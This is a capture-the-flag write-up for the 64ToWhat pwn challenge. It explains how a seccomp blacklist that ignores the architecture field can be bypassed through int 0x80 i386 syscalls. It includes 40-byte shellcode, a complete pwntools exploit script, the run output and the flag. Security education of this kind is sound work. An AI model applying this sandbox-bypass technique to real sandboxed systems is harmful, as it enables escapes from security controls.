# 64ToWhat — Pwn (id 90, docker)

> *One shellcode to rule them all.*  
> *The flag is in `flag.txt`.*

The challenge runs on a Docker instance launched through the API (`challenge_id: 90`). Once the instance was up, it gave us the host `imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443` with `conn_type: tcp`, and the `dist.zip` archive contained `main.c` along with the `chall` binary. The program reads 40 bytes of shellcode, installs a seccomp filter, then jumps into our code. The goal: read `flag.txt` while the usual system calls are blocked.

## One RWX page and forty bytes

The binary's code is short and to the point:

```c
#define CODE    0x40404000
#define PAGE    0x1000
#define SC_SIZE 0x28

unsigned char *code = mmap((void *)CODE, PAGE, PROT_READ | PROT_WRITE | PROT_EXEC,
                           MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
printf("Shellcode: ");
if (read(0, code, SC_SIZE) <= 0) exit(1);

sandbox();
((void (*)(void))code)();
```

Three things matter here: the code page is mapped RWX at the fixed address `0x40404000`, we get at most `0x28` = **40 bytes** of shellcode, and the seccomp filter kicks in just before execution jumps into the page.

## A seccomp filter that only looks at the syscall number

The filter builds a blacklist of syscall numbers:

```c
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
    BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),   /* no x32 ABI */
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    DENY(0), DENY(17), DENY(19), DENY(295), ... // read, pread64, readv, ...
    DENY(2), DENY(257), DENY(437), ...          // open, openat, openat2, ...
    DENY(59), DENY(322), ...                    // execve, execveat
    DENY(56), DENY(435), DENY(57), DENY(58), ... // clone, fork, vfork
    DENY(101), DENY(157), DENY(158), ...        // ptrace, prctl, arch_prctl
    ...
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
};
```

The `DENY(n)` macro expands to a comparison followed by an immediate return:

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, nr, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS)
```

In other words, if the syscall number equals `nr`, we jump to `KILL_PROCESS`; otherwise we skip the next line and keep going. The filter:

1. loads `seccomp_data.nr`;
2. kills if `nr >= 0x40000000` (blocking the x32 ABI, which uses that bit);
3. kills on a list of x86_64 syscall numbers (`read=0`, `open=2`, `execve=59`, etc.);
4. allows everything else with `SECCOMP_RET_ALLOW`.

The weakness is clear: **the filter never checks `seccomp_data.arch`** and only lists **x86_64** ABI numbers. The rest of the syscall table is wide open.

## Switching to the i386 ABI with `int 0x80`

From a 64-bit process, the `int 0x80` instruction triggers the legacy **i386 32-bit** syscall mechanism. The kernel then uses the 32-bit syscall table, and `seccomp_data.nr` contains that 32-bit number. Those numbers differ completely from the x86_64 ones:

| Wanted call | x86_64 number (blocked?) | i386 number (`int 0x80`) |
|-------------|--------------------------|--------------------------|
| `open`      | 2 (blocked)              | **5** (allowed: `fstat` on x86_64) |
| `read`      | 0 (blocked)              | **3** (allowed: `close` on x86_64) |
| `write`     | 1 (allowed)              | **4** (allowed: `stat` on x86_64) |
| `sendfile`  | 40 (allowed)             | **187** (allowed) |

The `nr >= 0x40000000` check is no obstacle (5, 3, and 187 are small), and none of these numbers appears in any `DENY(...)`. So we can open and read the file through `int 0x80`.

One size constraint remains: under the i386 ABI, arguments are 32-bit registers (`ebx`, `ecx`, `edx`, `esi`). Stack addresses (`0x7fff...`) and libc addresses do not fit in 32 bits and would get truncated. Fortunately, our code page sits at `0x40404000`, a valid 32-bit address mapped read/write/execute. We can therefore store the string `"flag.txt"` there at offset 32, i.e. `0x40404020`.

## Building the shellcode byte by byte

The budget is exactly 40 bytes, string included. We use 32 bytes for code and 8 bytes for `"flag.txt"` at offset 32. Since the page is mapped anonymously, it is zero-filled: the byte right after our 40 bytes is already `0`, so the string is NUL-terminated without us having to send it.

```asm
; --- open("flag.txt", O_RDONLY) via i386 ---
push 5
pop  rax              ; eax = 5 (i386 SYS_open)
mov  ebx, 0x40404020  ; pointer to "flag.txt"
xor  ecx, ecx         ; flags = O_RDONLY
xor  edx, edx         ; mode = 0
int  0x80             ; eax = fd

; --- sendfile(1, fd, NULL, 0x100) via i386 ---
mov  ecx, eax         ; ecx = input fd
push 1
pop  rbx              ; ebx = 1 (stdout)
xor  edx, edx         ; offset = NULL (use the file position)
mov  esi, 0x100       ; count = 256 bytes
xor  eax, eax
mov  al, 0xbb         ; eax = 187 (i386 SYS_sendfile)
int  0x80

; --- data at offset 32 (0x40404020) ---
db "flag.txt"
```

The byte count works out exactly:

| Instruction                          | Bytes |
|--------------------------------------|-------|
| `push 5; pop rax`                    | 3     |
| `mov ebx, 0x40404020`                | 5     |
| `xor ecx, ecx`                       | 2     |
| `xor edx, edx`                       | 2     |
| `int 0x80`                           | 2     |
| `mov ecx, eax`                       | 2     |
| `push 1; pop rbx`                    | 3     |
| `xor edx, edx`                       | 2     |
| `mov esi, 0x100`                     | 5     |
| `xor eax, eax; mov al, 0xbb`         | 4     |
| `int 0x80`                           | 2     |
| **Code total**                       | **32** |
| `"flag.txt"`                         | 8     |
| **Total**                            | **40** |

After `sendfile`, execution continues into the bytes of `"flag.txt"` and the program crashes (SIGSEGV), but that does not matter: `stdout` is unbuffered (`setvbuf(stdout, NULL, _IONBF, 0)`) and the flag has already been sent.

## The complete script

```python
#!/usr/bin/env python3
"""
Exploit 64ToWhat (pwn, BSides Algiers 2k26) — contournement seccomp par int 0x80.

Le filtre seccomp blackliste les numéros de syscall x86_64 (open=2, read=0, ...)
mais ne vérifie pas seccomp_data.arch. En passant par l'ABI 32 bits (int 0x80),
open devient 5, read devient 3, sendfile devient 187 : aucun n'est bloqué.

Usage:
  python3 solve.py local
  python3 solve.py <host>:443 tls
"""
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

# Page RWX à 0x40404000 (CODE). Le code fait 32 octets et "flag.txt" est placé
# à l'offset 32 (0x40404020), soit 40 octets au total (SC_SIZE).
sc  = b'\x6a\x05\x58'                 # push 5; pop rax           (i386 SYS_open = 5)
sc += b'\xbb\x20\x40\x40\x40'         # mov ebx, 0x40404020       ("flag.txt")
sc += b'\x31\xc9'                     # xor ecx, ecx              (O_RDONLY)
sc += b'\x31\xd2'                     # xor edx, edx
sc += b'\xcd\x80'                     # int 0x80                  open()
sc += b'\x89\xc1'                     # mov ecx, eax              (fd)
sc += b'\x6a\x01\x5b'                 # push 1; pop rbx           (stdout)
sc += b'\x31\xd2'                     # xor edx, edx              (offset = NULL)
sc += b'\xbe\x00\x01\x00\x00'         # mov esi, 0x100            (count)
sc += b'\x31\xc0\xb0\xbb'             # xor eax, eax; mov al, 0xbb (i386 SYS_sendfile = 187)
sc += b'\xcd\x80'                     # int 0x80                  sendfile()
sc += b'flag.txt'                      # offset 32 -> 0x40404020
assert len(sc) == 40, len(sc)


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    tls = len(sys.argv) > 2 and sys.argv[2] == 'tls'
    if target == 'local':
        p = process(['./chall'], cwd=os.path.dirname(os.path.abspath(__file__)))
    else:
        host, port = target.rsplit(':', 1)
        # L'instance Docker expose du TLS sur le port 443 (conn_type tcp).
        p = remote(host, int(port), ssl=tls)
    p.send(sc)
    data = p.recvall(timeout=5)
    sys.stdout.write(data.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

## Local test and remote instance

For the Docker instance, we first have to launch it:

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":90}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=90'
```

The response reports `host`, `port: 443`, `conn_type: tcp`. In practice port 443 speaks TLS: connect with `ncat --ssl-verify <host> 443` or with pwntools via `remote(host, 443, ssl=True)`.

With a dummy `flag.txt` locally:

```text
$ python3 solve.py local
Shellcode: shellmates{LOCAL_64}
```

Against the Docker instance (TLS on port 443):

```text
$ python3 solve.py imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443 tls
...
Shellcode: shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

## The flag

```text
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```
